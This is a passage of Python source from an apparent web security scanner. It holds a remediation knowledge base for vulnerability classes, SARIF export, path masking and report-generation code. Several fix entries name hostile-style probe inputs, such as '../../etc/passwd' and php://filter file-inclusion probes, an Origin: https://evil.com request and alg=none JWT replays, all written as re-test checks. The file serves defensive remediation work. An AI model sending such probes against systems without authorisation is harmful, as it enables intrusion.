     'Reject dangerous keys (__proto__, constructor, prototype) in merges '
     'and deep-assign helpers, build objects with Object.create(null), freeze '
     'Object.prototype where practical, and upgrade affected libraries. '
     'Re-test the payload to confirm no property lands on the prototype.'),
    ('Race Condition', 'Race Condition',
     'Make the sensitive operation atomic: perform the check and the state '
     'change in one DB transaction with SELECT ... FOR UPDATE / a unique '
     'constraint, or use idempotency keys and distributed locks. Re-run the '
     'parallel burst to confirm only one request succeeds.'),
    # --- access / transport ------------------------------------------------
    ('Path Traversal', 'Path Traversal',
     'Resolve the requested path with realpath and require it to stay inside '
     'the intended root (os.path.commonpath check), allowlist exact file '
     'names instead of taking a path, and reject .., null bytes and absolute '
     'paths. Disable remote includes, then re-test the traversal payload.'),
    ('Local File Inclusion', 'Local File Inclusion',
     'Allowlist file names (never accept a path), canonicalise and confirm '
     'the resolved path stays under the app root, and disable '
     'allow_url_include / dynamic includes. Re-run the ../../etc/passwd and '
     'php://filter probes to confirm rejection.'),
    ('Remote File Inclusion', 'Remote File Inclusion',
     'Disable remote includes (allow_url_include=Off, no URL-taking '
     'include), allowlist the permitted files server-side, and validate the '
     'canonical path stays in the app root. Re-test with a remote URL '
     'payload.'),
    ('File Inclusion', 'File Inclusion',
     'Use an allowlist of permitted files instead of user-supplied paths, '
     'canonicalise and confine the result to the app root, and turn off '
     'remote URL inclusion. Re-test the original payload to confirm it no '
     'longer resolves.'),
    ('LFI', 'Local File Inclusion',
     'Allowlist file names (never accept a path), canonicalise and confirm '
     'the resolved path stays under the app root, and disable '
     'allow_url_include / dynamic includes. Re-run the ../../etc/passwd and '
     'php://filter probes to confirm rejection.'),
    ('RFI', 'Remote File Inclusion',
     'Disable remote includes (allow_url_include=Off, no URL-taking '
     'include), allowlist the permitted files server-side, and validate the '
     'canonical path stays in the app root. Re-test with a remote URL '
     'payload.'),
    ('File Upload', 'Insecure File Upload',
     'Validate uploads server-side: allowlist extensions and MIME types, '
     'check content (magic bytes), rename files to random names, store them '
     'outside the web root and serve them through a handler, keep executable '
     'permissions off, and scan for malware. Re-upload the original file to '
     'confirm it is rejected or served non-executable.'),
    ('Open Redirect', 'Open Redirect',
     'Allowlist redirect targets (same-origin paths or a fixed set of '
     'domains) and never redirect to a raw user-supplied URL; reject '
     'protocol-relative (//evil) and @-trick values. Re-test the redirect '
     'parameter to confirm only allowlisted targets are honoured.'),
    ('IDOR', 'IDOR',
     'Enforce server-side authorisation on every object access: check that '
     'the requester owns/may read the requested ID before returning data - '
     'never rely on IDs being unguessable. Return 403/404 for unauthorised '
     'access and re-run the ID-swap request to confirm it is denied.'),
    ('Insecure Direct Object', 'IDOR',
     'Authorise every object reference server-side against the session, and '
     'replace sequential IDs with non-guessable ones as defence in depth. '
     'Re-test the ID swap to confirm denial.'),
    ('Broken Function Level Authorization', 'Broken Function Level Authorization',
     'Deny by default: require authentication and an explicit role/permission '
     'check on every route, including ones the UI never links to. Hide '
     'unauthorised functions, re-check on HTTP-method changes, and re-run the '
     'elevated call with a low-privilege session to confirm 403.'),
    ('Mass Assignment', 'Mass Assignment',
     'Bind only the intended fields (explicit allowlist / DTOs / serializer '
     'fields) and never mass-assign the request body onto the model. Block '
     'privilege fields (role, is_admin, balance) and re-submit them to '
     'confirm they are ignored.'),
    # Before 'Authentication': "Firebase Authentication - Fingerprint" and
    # "Google Firebase DB URL Finder" both contain "authentication"/need the
    # Firebase rules fix, not the generic login-policy fix (live report
    # 2026-10-22 showed the MFA text pasted under a Firebase finding).
    ('Firebase', 'Firebase Exposure',
     'Lock the Firebase project down: set Firestore/Realtime Database/'
     'Storage rules to deny-by-default (authenticated reads, no public '
     'writes), restrict API keys by referrer/app, and purge sample or '
     'publicly-readable collections of real data. Re-request the database '
     'REST endpoint (https://<project>.firebaseio.com/.json) without '
     'credentials to confirm reads and writes are refused.'),
    ('Authentication', 'Authentication',
     'Enforce MFA, a minimum-entropy password policy with breach-password '
     'screening, and rate-limiting/account lockout with generic login errors. '
     'Rotate any credentials exposed during testing and audit session '
     'lifetime (short expiry, invalidation on password change). Re-test the '
     'login flow to confirm MFA is required, a breached password is refused '
     'and lockout triggers after repeated failures.'),
    ('Weak Password', 'Weak Password',
     'Ban weak/breached passwords (HaveIBeenPwned k-anonymity or an '
     'equivalent list), enforce length over composition, add MFA, and '
     'rate-limit attempts with lockout. Force a reset for every credential '
     'found during the test, then re-test login with the old weak password '
     'to confirm it is refused.'),
    ('Default Credentials', 'Default Credentials',
     'Change every vendor default account before deployment or disable the '
     'account, enforce MFA, and block logins with known default pairs. '
     'Rotate the credentials found in this test and scan for other services '
     'still on defaults, then re-test login with the default pair to confirm '
     'it no longer works.'),
    ('Brute Force', 'Brute Force',
     'Rate-limit per account and per source IP with exponential backoff and '
     'lockout/verification after repeated failures, add MFA, and return '
     'identical errors for unknown user vs wrong password. Monitor the auth '
     'logs for replay attempts.'),
    ('Session Fixation', 'Session Fixation',
     'Issue a new session ID on login and privilege change, expire the '
     'pre-auth session, and set cookies with Secure, HttpOnly and SameSite. '
     'Add absolute/idle timeouts and server-side invalidation on logout. '
     'Log in with a pre-auth cookie captured beforehand to confirm a new ID '
     'is issued and the old one is rejected.'),
    ('Session Management', 'Session Management',
     'Set session cookies Secure + HttpOnly + SameSite=Lax/Strict, regenerate '
     'the ID on login, enforce short idle and absolute timeouts with '
     'server-side invalidation on logout, and never expose session IDs in '
     'URLs. Log in again and re-test to confirm the ID rotates, the cookie '
     'flags are set, and an old ID is rejected after logout.'),
    ('JWT', 'JWT',
     'Sign with a strong algorithm (RS256/EdDSA or HS256 with a 256-bit '
     'secret), reject alg=none and never accept the public key as an HMAC '
     'secret, keep expiry short with server-side revocation for logout, and '
     'store the token outside JS-readable storage where possible. Rotate any '
     'secret cracked during testing, then replay the old token and an '
     'alg=none token to confirm both are rejected.'),
    ('Cookie', 'Cookie',
     'Set Secure, HttpOnly and SameSite=Lax (Strict for auth cookies) on '
     'every session cookie, scope Path/Domain narrowly, and avoid persisting '
     'sensitive data client-side. Re-check the Set-Cookie header after the '
     'change.'),
    ('CORS', 'CORS',
     'Return Access-Control-Allow-Origin only for an explicit allowlist of '
     'trusted origins, never reflect arbitrary origins (especially with '
     'Allow-Credentials: true), and do not expose sensitive headers. Re-send '
     'an Origin: https://evil.com request to confirm it is not allowed.'),
    ('GraphQL', 'GraphQL Introspection',
     'Disable introspection in production, require authentication and '
     'per-field authorisation on every query/mutation, and add depth/complexity '
     'limits. Re-run the introspection query to confirm it is refused.'),
    ('Open API Endpoint', 'Open API Endpoint',
     'Require authentication and authorisation on every API route (deny by '
     'default), return minimal data, and rate-limit unauthenticated calls. '
     'Re-request the endpoint without a token to confirm 401/403.'),
    # --- exposure / misconfiguration --------------------------------------
    ('Directory Listing', 'Directory Listing',
     'Turn off directory indexes (Apache: Options -Indexes; nginx: autoindex '
     'off; IIS: directory browsing off), then remove the backup/archive and '
     'source files the listing exposed from the web root. Re-request the '
     'directory to confirm it returns 403/404 or an index page.'),
    ('Missing Security Header', 'Missing Security Headers',
     'Send X-Frame-Options: DENY (plus CSP frame-ancestors), '
     'X-Content-Type-Options: nosniff, a Content-Security-Policy, '
     'Strict-Transport-Security (max-age >= 31536000; includeSubDomains) and '
     'Referrer-Policy on every response. Re-scan the headers to confirm all '
     'six are present.'),
    ('Weak Security Header', 'Missing Security Headers',
     'Tighten the header values: HSTS with a long max-age (and '
     'preload/includeSubDomains), a CSP without unsafe-inline, X-Frame-Options '
     'DENY rather than SAMEORIGIN, and drop server/version tokens. Re-scan '
     'to confirm.'),
    ('Security Header', 'Missing Security Headers',
     'Add the standard response headers on every route: X-Frame-Options (or '
     'frame-ancestors), X-Content-Type-Options: nosniff, CSP, HSTS and '
     'Referrer-Policy. Re-scan the affected URL to confirm they are sent.'),
    ('Sensitive Comment', 'Sensitive Comment',
     'Strip developer comments, TODO/internal notes, commented-out code and '
     'file paths from production HTML/JS, and add a build step that minifies '
     'and reviews output. Re-fetch the page and grep for the comment to '
     'confirm it is gone.'),
    ('phpinfo', 'phpinfo Exposure',
     'Delete the phpinfo()/info.php script from the web root (or block '
     'phpinfo.php at the web server/WAF) - it discloses versions, paths and '
     'environment variables, often including secrets. Rotate any credentials '
     'it exposed, then re-request the URL to confirm 404/403.'),
    ('Exposed .git', 'Exposed .git Directory',
     'Block .git (and dotfiles generally) at the web server - deny all '
     'hidden directories - and purge deployed repositories from the web root. '
     'Treat everything in the history as leaked: rotate credentials found in '
     'git log and re-request /.git/HEAD to confirm denial.'),
    ('Exposed Sensitive File', 'Exposed Sensitive File',
     'Remove .env, configs, dumps and backups from the web root and deny '
     'sensitive extensions (.env, .bak, .sql, .zip, .old, ~) at the server. '
     'Rotate every credential in the exposed file, then re-request it to '
     'confirm 403/404.'),
    ('Backup', 'Exposed Backup File',
     'Move backups out of the web root (or deny backup extensions at the '
     'server), and rotate any credentials stored in them. Re-request the '
     'backup URL to confirm it is no longer served.'),
    ('Sensitive Information', 'Sensitive Information Disclosure',
     'Remove internal detail from responses: disable stack traces and '
     'verbose errors in production, drop commented-out code and internal '
     'paths/emails, and serve generic error pages. Re-fetch and grep the '
     'response to confirm the disclosure is gone.'),
    ('Information Disclosure', 'Sensitive Information Disclosure',
     'Turn off verbose errors/debug output in production, return generic '
     'error pages, and remove internal paths/identifiers from responses. '
     'Re-check the affected URL to confirm nothing sensitive remains.'),
    ('Server Version Disclosure', 'Server Version Disclosure',
     'Hide version banners: Apache ServerTokens Prod / ServerSignature Off, '
     'nginx server_tokens off, remove X-Powered-By, and strip identifying '
     'error-page footers. Re-scan the headers to confirm no version is '
     'leaked.'),
    ('Version Disclosure', 'Server Version Disclosure',
     'Suppress version strings in headers, error pages and generator tags '
     '(ServerTokens Prod / server_tokens off / X-Powered-By removed). Re-scan '
     'the same endpoints and error pages to confirm no version is disclosed.'),
    ('HTTP Method', 'Dangerous HTTP Method',
     'Disable unused verbs at the server (Apache LimitExcept / nginx limit_except, '
     'IIS remove handlers) and reject PUT/DELETE/TRACE/CONNECT with 405 where '
     'they are not required; block TRACE to stop XST. Re-run the OPTIONS '
     'probe to confirm only expected methods are advertised.'),
    ('Subdomain Takeover', 'Subdomain Takeover',
     'Delete the dangling DNS record pointing at the unclaimed service (or '
     'reclaim and configure the resource). Re-resolve the subdomain to '
     'confirm it no longer CNAMEs to an unclaimed provider.'),
    ('Business Logic', 'Business Logic Flaw',
     'Re-validate the rule server-side on every request (price, quantity, '
     'state transitions, step order) instead of trusting client-side flow, '
     'and add idempotency/transaction checks for money-moving operations. '
     'Replay the crafted request to confirm it is rejected.'),
    ('Security Misconfiguration', 'Security Misconfiguration',
     'Harden the running configuration to a known baseline: remove default '
     'accounts and sample apps, disable debug/development modes, drop unused '
     'modules and ports, keep error pages generic, and manage config as '
     'version-controlled code. Re-scan to confirm the exposure is closed.'),
    ('Rate Limit', 'Missing Rate Limiting',
     'Add per-account and per-IP rate limiting with backoff on login, '
     'password reset, OTP and expensive endpoints, and alert on bursts. '
     'Re-run the flood to confirm requests are throttled with 429.'),
    ('Clickjacking', 'Clickjacking',
     'Send X-Frame-Options: DENY (or CSP frame-ancestors \'none\') on every '
     'page, and keep CSP present as defence in depth. Re-load the page in an '
     'attacker iframe to confirm it does not render.'),
    # --- CDN / TLS / vhost surface: recon-class findings that still carry
    # --- a real fix (2026-10-23: these all fell through to GENERIC_FIX and
    # --- got "constrain this input at the trust boundary" - nonsense for a
    # --- Varnish purge, an MX record or a TLS version probe).
    ('Varnish', 'Unauthenticated Cache Purge',
     'Require authentication for cache purge/ban at the edge: allow PURGE '
     'and BAN only from a trusted admin ACL (Varnish: if (client.ip !~ '
     'purge_acl) { return (synth(405)); }; nginx: allow/deny or '
     'limit_except) and never expose the purge listener publicly. '
     'Re-send an unauthenticated PURGE request to confirm it returns '
     '403/405.'),
    ('Fastly', 'CDN Debug Header Exposure',
     'Turn the debug response off at the edge (Fastly: disable '
     'Fastly-Debug / Debug headers in the service configuration or VCL) so '
     'cache paths, TTLs, digests and surrogate keys never reach clients. '
     'Re-send a request with the Fastly-Debug header to confirm the debug '
     'header is no longer returned.'),
    ('TLS Version', 'Weak TLS Version Support',
     'Retire anything below TLS 1.2 on every listener: set the minimum '
     'protocol (nginx: ssl_protocols TLSv1.2 TLSv1.3; Apache: SSLProtocol '
     '-all +TLSv1.2 +TLSv1.3) and drop export/legacy cipher suites. '
     'Re-run the TLS version probe (sslscan / testssl.sh / nuclei '
     'tls-version) to confirm only TLS 1.2 and 1.3 negotiate.'),
    ('robots.txt', 'robots.txt Information Disclosure',
     'Review robots.txt line by line: Disallow entries advertise the '
     'sensitive paths they hide - remove those entries and deny the real '
     'paths at the server (auth or 403) instead of asking crawlers to skip '
     'them. Re-fetch /robots.txt and request each listed path to confirm '
     'the sensitive paths are refused and no longer advertised.'),
    ('options method', 'Allowed HTTP Methods',
     'Disable the verbs the application does not need at the server or '
     'proxy (Apache LimitExcept / nginx limit_except / IIS requestFiltering) '
     'and reject PUT/DELETE/TRACE/CONNECT with 405 where they are not '
     'required; block TRACE outright to prevent cross-site tracing. Re-run '
     'the OPTIONS probe against the affected URL to confirm only the '
     'methods the application actually uses are advertised.'),
    ('RDAP', 'WHOIS/RDAP Registrant Exposure',
     'Enable registrar privacy/redaction on the domain so RDAP and whois '
     'stop publishing the registrant name, address, email and phone; where '
     'the registry forbids redaction, publish only an abuse contact. '
     'Re-query the RDAP endpoint to confirm the registrant details are '
     'redacted.'),
    ('vhost', 'Wildcard Vhost / Catch-All',
     'Stop the wildcard vhost answering every Host header with the real '
     'site: make the default vhost return 404 for unknown Host headers so '
     'random hostnames cannot masquerade as hidden services or serve a '
     'soft-404 page for every missing path. Re-probe a random Host header '
     '(and each reported vhost) to confirm unknown hosts answer 404 and '
     'only real vhosts respond distinctly.'),
]

#: Fix used only for a finding class Athena has never seen before.  Still
#: actionable - it is never a "consult vendor guidance" placeholder.
GENERIC_FIX = (
    'Constrain this input at the trust boundary: allowlist accepted values '
    'and types, encode/escape output for its context, deny by default on '
    'failure, and authorise the action server-side on every request. Then '
    'replay the exact payload from the finding against the affected URL to '
    'confirm it is rejected.'
)

#: Finding types that are pure recorded observations (DNS records,
#: certificate fields, technology fingerprints).  They are not
#: vulnerabilities, so they get an honest "nothing to patch - record it and
#: re-look" advisory instead of the input-hardening fallback, which read as
#: nonsense under an MX record or a Wappalyzer row (live report 2026-10-23).
OBSERVATION_TYPE_KEYS = (
    'record detection', 'mx record', 'ns record', 'spf record',
    'txt record', 'ssl certificate issuer', 'certificate issuer',
    'ssl issuer', 'ssl dns names', 'wappalyzer', 'tech detect',
    'technology detection',
)

#: What a trainee should actually do with an observation-class finding.
OBSERVATION_FIX = (
    'This is a recorded observation (DNS, certificate or fingerprint '
    'data), not a vulnerability - there is nothing to patch on the target. '
    'Add it to the asset inventory and treat any future change to it as an '
    'event to review (unexpected NS/MX or certificate changes can signal '
    'hijacking or shadowing). Re-run the same lookup (dig / openssl '
    's_client / the matching probe) to confirm the recorded value still '
    'matches what you intend to publish.'
)


def resolve_fix(vuln_type: Any) -> Tuple[str, str]:
    """Map a detected finding type to ``(issue label, concrete fix)``.

    Matching is a case-insensitive substring test against FIX_KB in table
    order, so the most specific class wins (``NoSQL Injection`` before
    ``SQL Injection``).  Findings that are pure recorded observations fall
    through to :data:`OBSERVATION_FIX` ("nothing to patch - re-look to
    confirm"), and only a truly unknown class keeps its own name with
    :data:`GENERIC_FIX` - never a placeholder sentence.
    """
    vt = str(vuln_type or '').strip()
    if not vt:
        return '', GENERIC_FIX
    lowered = vt.lower()
    for match_key, issue, fix in FIX_KB:
        if match_key.lower() in lowered:
            return issue, fix
    for obs_key in OBSERVATION_TYPE_KEYS:
        if obs_key in lowered:
            return vt, OBSERVATION_FIX
    return vt, GENERIC_FIX


#: Sentence boundary used to turn a FIX_KB paragraph into numbered steps.
#: The lookbehinds keep abbreviations ("e.g.", "i.e.", "etc.") from splitting,
#: and the next character must be an opening quote or an uppercase letter so
#: IPs ("169.254.169.254"), versions and clauses ("Req 8.2") never split.
_SENTENCE_SPLIT = re.compile(
    r'(?<!e\.g)(?<!i\.e)(?<!etc)(?<!vs)(?<!cf)\.\s+(?=[A-Z"\'])')

#: Verbs that mark the verification sentence of a FIX_KB entry - the probe
#: that proves the weakness is actually closed.
VERIFY_STEP_RE = re.compile(
    r'(?i)\b(re-test|retest|re-run|rerun|re-scan|rescan|re-check|replay|'
    r'confirm|verify|re-request|re-fetch|re-send|re-resolve|re-evaluat\w*|'
    r'prove|re-load|reload|re-open|re-opened|re-submit|re-login|re-login)\b')


def is_verify_step(step: Any) -> bool:
    """True when a fix step is the "prove it is closed" re-test step."""
    return bool(step) and bool(VERIFY_STEP_RE.search(str(step)))


def fix_steps(fix: Any) -> List[str]:
    """Split a fix paragraph into short, numbered, training-friendly steps.

    FIX_KB entries are written as "change this -> harden that -> re-test to
    prove it": this splits them so a trainee can follow them one at a time.
    A fragment too short to stand alone (an abbreviation tail, an unsplit
    clause) is folded back into the previous step instead of becoming a
    stub - unless it is the verification step, which always stays visible.
    Every step ends with a full stop.
    """
    text = str(fix or '').strip()
    if not text:
        return []
    parts = [p.strip() for p in _SENTENCE_SPLIT.split(text) if p and p.strip()]
    steps: List[str] = []
    for part in parts:
        # fold a stub (shorter than 24 chars) into the step before it,
        # but never hide the re-test that proves the fix worked
        if steps and len(part) < 24 and not is_verify_step(part):
            steps[-1] = f"{steps[-1].rstrip()} {part}"
            continue
        steps.append(part)
    out: List[str] = []
    for step in steps:
        step = step.strip()
        if not step:
            continue
        if not step.endswith(('.', '!', '?')):
            step += '.'
        out.append(step)
    return out


#: Absolute paths that name a user home directory, in either slash style.
_HOME_PATH_RE = re.compile(
    r'(?i)([a-z]:[\\/](?:users|home)[\\/][^\\/\s"\'<>]+'
    r'|/(?:home|Users)/[^/\s"\'<>]+)')


def mask_paths(text: Any) -> str:
    """Collapse the operator's home directory to ``~`` in report output.

    Engines are reported by path (``.../sqlmap.py``), which is genuinely
    useful when reproducing a run - but a client-facing report must not
    leak the username of whoever ran the scan.  Only the user segment is
    replaced, the rest of the path stays intact so the tool is still
    identifiable.
    """
    s = str(text) if text is not None else ''
    if not s:
        return s
    try:
        home = os.path.expanduser('~')
    except (OSError, RuntimeError):
        home = ''
    if home and home in s:
        s = s.replace(home, '~')
    return _HOME_PATH_RE.sub('~', s)


def mask_paths_deep(value: Any, depth: int = 0) -> Any:
    """``mask_paths`` over every string in a nested dict/list/tuple report."""
    if depth > 14:
        return value
    if isinstance(value, str):
        return mask_paths(value)
    if isinstance(value, dict):
        return {k: mask_paths_deep(v, depth + 1) for k, v in value.items()}
    if isinstance(value, list):
        return [mask_paths_deep(v, depth + 1) for v in value]
    if isinstance(value, tuple):
        return tuple(mask_paths_deep(v, depth + 1) for v in value)
    return value


#: Athena severity -> SARIF level.  SARIF has no CRITICAL, so critical and
#: high both surface as errors (VS Code red), medium as warnings, the rest
#: as notes.  Unknown/empty severities degrade to note, never crash.
SARIF_LEVELS = {
    'CRITICAL': 'error',
    'HIGH': 'error',
    'MEDIUM': 'warning',
    'LOW': 'note',
    'INFO': 'note',
    '': 'note',
}


def _sarif_rule_id(vuln_type: str) -> str:
    """Stable rule id from a finding type, e.g. 'SQL Injection' -> 'sql-injection'."""
    slug = ''.join(c.lower() if c.isalnum() else '-' for c in str(vuln_type or 'finding'))
    slug = '-'.join(filter(None, slug.split('-')))
    return f"athena/{slug or 'finding'}"


def is_false_positive_finding(v: Any) -> bool:
    """True when a finding carries an explicit false-positive marker.

    Only explicit markers count: ``false_positive is True`` (operator or
    lifecycle triage) or ``state == 'false_positive'`` (FindingState value).
    AI hypotheses, ``inconclusive`` verifications, and unreviewed findings
    are NOT false positives and are always kept.
    """
    if not isinstance(v, dict):
        return False
    if v.get('false_positive') is True:
        return True
    return str(v.get('state') or '').lower() == 'false_positive'


def build_sarif(target: Any, vulnerabilities: Any) -> Dict[str, Any]:
    """Build a SARIF 2.1.0 log from Athena findings (pure, never raises).

    Shared by live ``export_to_sarif`` and history re-exports so the
    VS Code extension and GitHub code scanning see identical rule ids.
    Non-dict findings are dropped; explicitly FP-marked findings are
    excluded (the operator rule: no FP rows in machine outputs either).
    Missing fields degrade gracefully.
    """
    try:
        from modules import ATHENA_VERSION as _ver
    except Exception:
        _ver = "1.0.0"
    vulns = [v for v in (vulnerabilities or [])
             if isinstance(v, dict) and not is_false_positive_finding(v)]
    rules: Dict[str, Dict[str, Any]] = {}
    results: List[Dict[str, Any]] = []
    for v in vulns:
        vtype = str(v.get('type') or 'Finding')
        rule_id = _sarif_rule_id(vtype)
        if rule_id not in rules:
            rules[rule_id] = {
                'id': rule_id,
                'name': vtype,
                'shortDescription': {'text': vtype},
                'fullDescription': {'text': str(v.get('description') or vtype)[:1000]},
            }
        level = SARIF_LEVELS.get(str(v.get('severity') or '').upper(), 'note')
        uri = str(v.get('url') or '')
        message = str(v.get('description') or vtype)
        evidence = v.get('evidence')
        if isinstance(evidence, dict) and evidence.get('proof'):
            message = f"{message} | Proof: {evidence['proof']}"[:2000]
        result: Dict[str, Any] = {
            'ruleId': rule_id,
            'level': level,
            'message': {'text': message[:2000]},
        }
        if uri:
            result['locations'] = [{
                'physicalLocation': {'artifactLocation': {'uri': uri}},
            }]
        verification = v.get('verification')
        if isinstance(verification, dict) and verification.get('status'):
            result['properties'] = {
                'athenaVerification': str(verification.get('status')),
                'athenaVerified': bool(v.get('verified')),
            }
        results.append(result)
    return {
        '$schema': 'https://json.schemastore.org/sarif-2.1.0.json',
        'version': '2.1.0',
        'runs': [{
            'tool': {'driver': {
                'name': 'Athena Security Suite',
                'version': str(_ver),
                'informationUri': 'https://github.com/Micatob/Athena',
                'rules': sorted(rules.values(), key=lambda r: r['id']),
            }},
            'automationDetails': {'id': f"athena/{target or 'unknown'}"},
            'results': results,
        }],
    }


def agent_finding_to_vuln(finding: Dict[str, Any]) -> Dict[str, Any]:
    """Shape one agent ``Finding`` dict for the existing report pipeline.

    Deterministic and redacting: no CVE ids, no manufactured scores - only
    fields the finding model already carries.  The validation state is made
    explicit (``verified`` / ``assessment_label`` and a description prefix)
    so a report can never present an unverified agent observation as a
    confirmed vulnerability.  Secrets are redacted defensively.
    """
    try:
        from modules.findings import SecretRedactor
        redact = SecretRedactor.redact
    except Exception:  # pragma: no cover
        def redact(text: Any) -> str:
            return str(text or "")
    if not isinstance(finding, dict):
        return {}
    state = str(finding.get("state") or "discovered")
    metadata = finding.get("metadata")
    metadata = metadata if isinstance(metadata, dict) else {}
    verified = state == "confirmed"
    label = str(metadata.get("assessment_label") or "").strip().lower()
    if label not in ("suspected", "inconclusive"):
        label = "confirmed" if verified else "suspected"
    title = redact(str(finding.get("title") or "Agent observation"))[:200]
    description = redact(str(finding.get("description") or ""))[:4000]
    # Visible distinction in every rendered format: validated vs unverified.
    prefix = (f"[Agent assessment - validated] " if verified
              else f"[Agent assessment - unverified: {label}] ")
    return {
        "type": title,
        "severity": str(finding.get("severity") or "info").upper(),
        "url": redact(str(finding.get("affected_asset") or ""))[:500],
        "description": prefix + description,
        "impact": redact(str(finding.get("impact") or ""))[:2000],
        "remediation": redact(str(finding.get("remediation") or ""))[:2000],
        "verified": verified,
        "assessment_label": label,
        "state": state,
        # Sprint 14: latest deterministic verification verdict ("" = never
        # evaluated).  Lets a report distinguish supported / insufficient /
        # contradicted / confirmed without overstating anything.
        "verification_status": str(
            (metadata.get("verification_status") or ""))[:40],
        "evidence_ids": [str(e) for e in
                         (finding.get("evidence_ids") or [])][:20],
        "source": "agent_assessment",
        "finding_id": str(finding.get("id") or ""),
        "id": str(finding.get("id") or ""),
    }


class ReportGenerator:
    """Professional report generator focused on security auditing and remediation."""

    #: Maximum unique findings itemized in the report body.  Everything above
    #: this is still counted in ``audit_summary`` and flagged as truncated.
    MAX_REPORT_FINDINGS = 100

    def __init__(self):
        self.logger = logging.getLogger(__name__)

    #: Discovery keys whose presence proves the recon phase ran.  An empty
    #: dict means the mode never invoked discovery (e.g. ``-m vuln``) - the
    #: report must say "not scanned", never "none detected".
    DISCOVERY_KEYS = ('urls', 'subdomains', 'ports', 'technologies',
                      'technologies_with_confidence', 'admin_panels',
                      'login_forms')

    @classmethod
    def _discovery_ran(cls, discovery: Any) -> bool:
        if not isinstance(discovery, dict):
            return False
        return any(k in discovery for k in cls.DISCOVERY_KEYS)

    def generate_comprehensive_report(self, results: Dict[str, Any]) -> Dict[str, Any]:
        """Generate comprehensive penetration test report with professional auditor focus."""
        # Filter and deduplicate vulnerabilities
        results = results if isinstance(results, dict) else {}
        all_vulns = results.get('vulnerabilities', []) or []
        if not isinstance(all_vulns, list):
            all_vulns = []
        # Sprint 12: autonomous assessment findings join the same pipeline,
        # but only when explicitly supplied - without this key existing
        # reports are generated exactly as before (backward compatible).
        agent_findings = results.get('agent_findings') or []
        if isinstance(agent_findings, list) and agent_findings:
            all_vulns = list(all_vulns) + [
                agent_finding_to_vuln(f) for f in agent_findings
                if isinstance(f, dict)]
            # Exports (SARIF/CSV) read results['vulnerabilities'] later.
            results['vulnerabilities'] = all_vulns
        deduped_vulns = self._dedup_vulnerabilities(all_vulns)
        filtered_vulns = deduped_vulns[:self.MAX_REPORT_FINDINGS]

        # Categorize vulnerabilities (findings are mixed-case across modules).
        # Non-dict entries (None from a failed check merge) are dropped here
        # with a debug log - they must never crash report generation.
        _dropped = sum(1 for v in filtered_vulns if not isinstance(v, dict))
        if _dropped:
            self.logger.debug('dropped %d non-dict finding(s) from report',
                              _dropped)
            filtered_vulns = [v for v in filtered_vulns if isinstance(v, dict)]

        def _sev(v: Dict[str, Any]) -> str:
            return str(v.get('severity') or '').upper()
        critical_vulns = [v for v in filtered_vulns if _sev(v) == 'CRITICAL']
        high_vulns = [v for v in filtered_vulns if _sev(v) == 'HIGH']
        medium_vulns = [v for v in filtered_vulns if _sev(v) == 'MEDIUM']
        low_vulns = [v for v in filtered_vulns if _sev(v) == 'LOW']
        info_vulns = [v for v in filtered_vulns if _sev(v) in ('INFO', '')]

        # Group by vulnerability type
        vulns_by_type = {}
        for v in filtered_vulns:
            if not isinstance(v, dict):
                continue
            vtype = v.get('type', 'Unknown') or 'Unknown'
            if vtype not in vulns_by_type:
                vulns_by_type[vtype] = []
            vulns_by_type[vtype].append(v)

        # Deduplicate exploitation results
        exploitation_attempts = list(results.get('exploitation') or [])
        unique_exploits = self._deduplicate_exploitation_results(exploitation_attempts)
        exploit_counts = {'confirmed': 0, 'possible': 0, 'inconclusive': 0}
        proof_counts: Dict[str, int] = {}
        for attempt in exploitation_attempts:
            if not isinstance(attempt, dict):
                continue
            key = str(attempt.get('status', '')).lower()
            if key in exploit_counts:
                exploit_counts[key] += 1
            proof = str(attempt.get('proof_kind') or 'none').lower()
            proof_counts[proof] = proof_counts.get(proof, 0) + 1

        # Cross-tool correlation stats (native + nuclei merge).
        correlation = results.get('correlation')
        if not isinstance(correlation, dict):
            correlation = {}
        
        # Generate detailed analysis
        vulnerability_details = self._generate_vulnerability_details(filtered_vulns)

        no_findings = len(filtered_vulns) == 0 and not unique_exploits
        discovery = results.get('discovery') or {}
        if not isinstance(discovery, dict):
            discovery = {}

        # The findings registry is only populated by engagement workflows;
        # fall back to the scan's own (deduplicated) findings so the section
        # is never silently empty.
        registry = self._summarize_findings(results.get('findings'))
        if not registry:
            registry = [
                {
                    'id': v.get('id') or f'find-{idx:03d}',
                    'title': ('%s at %s' % (v.get('type', 'finding'),
                                            v.get('url', '')))[:140],
                    'type': str(v.get('type', '')),
                    'url': str(v.get('url', '')),
                    'severity': str(v.get('severity', 'INFO')).upper(),
                    'state': str(v.get('state', 'discovered')),
                    'affected_asset': str(v.get('url', '')),
                    'confidence': v.get('confidence'),
                    'verified': bool(v.get('verified')),
                    'verification': (
                        str((v.get('verification') or {}).get('status', ''))
                        if isinstance(v.get('verification'), dict) else ''),
                    'has_evidence': (isinstance(v.get('evidence'), dict)
                                     and bool(v.get('evidence'))),
                }
                for idx, v in enumerate(filtered_vulns, 1)
            ]

        summary = {
            'total_vulnerabilities': len(filtered_vulns),
            'severity_breakdown': {
                'critical': len(critical_vulns),
                'high': len(high_vulns),
                'medium': len(medium_vulns),
                'low': len(low_vulns),
                'info': len(info_vulns)
            },
            'assets_discovered': {
                'urls': len(discovery.get('urls') or []),
                'subdomains': len(discovery.get('subdomains') or []),
                'open_ports': len(discovery.get('ports') or []),
                'technologies': len(discovery.get('technologies') or [])
            },
            'successful_demonstrations': len(unique_exploits),
            'exploitation_attempted': len(exploitation_attempts),
            'exploitation_confirmed': exploit_counts['confirmed'],
            'exploitation_possible': exploit_counts['possible'],
            'exploitation_inconclusive': exploit_counts['inconclusive'],
            'exploitation_by_proof': proof_counts,
            'corroborated_findings': int(correlation.get('corroborated', 0) or 0),
            'tool_only_findings': int(correlation.get('tool_only', 0) or 0),
            'auth_authenticated': bool((discovery.get('auth') or {}).get('authenticated', False))
            if isinstance(discovery.get('auth'), dict) else False,
            'auth_login_url': str((discovery.get('auth') or {}).get('login_url') or '')
            if isinstance(discovery.get('auth'), dict) else '',
            'headless_status': str((discovery.get('headless') or {}).get('status') or 'skipped')
            if isinstance(discovery.get('headless'), dict) else 'skipped',
            'headless_pages_visited': int((discovery.get('headless') or {}).get('pages_visited', 0) or 0),
            'headless_urls_found': int((discovery.get('headless') or {}).get('urls_found', 0) or 0),
            'headless_urls_added': int((discovery.get('headless') or {}).get('urls_added', 0) or 0),
            'headless_forms_found': int((discovery.get('headless') or {}).get('forms_found', 0) or 0),
            'risk_rating': self._calculate_overall_risk(
                critical_vulns, high_vulns, medium_vulns),
            'raw_finding_count': len(all_vulns),
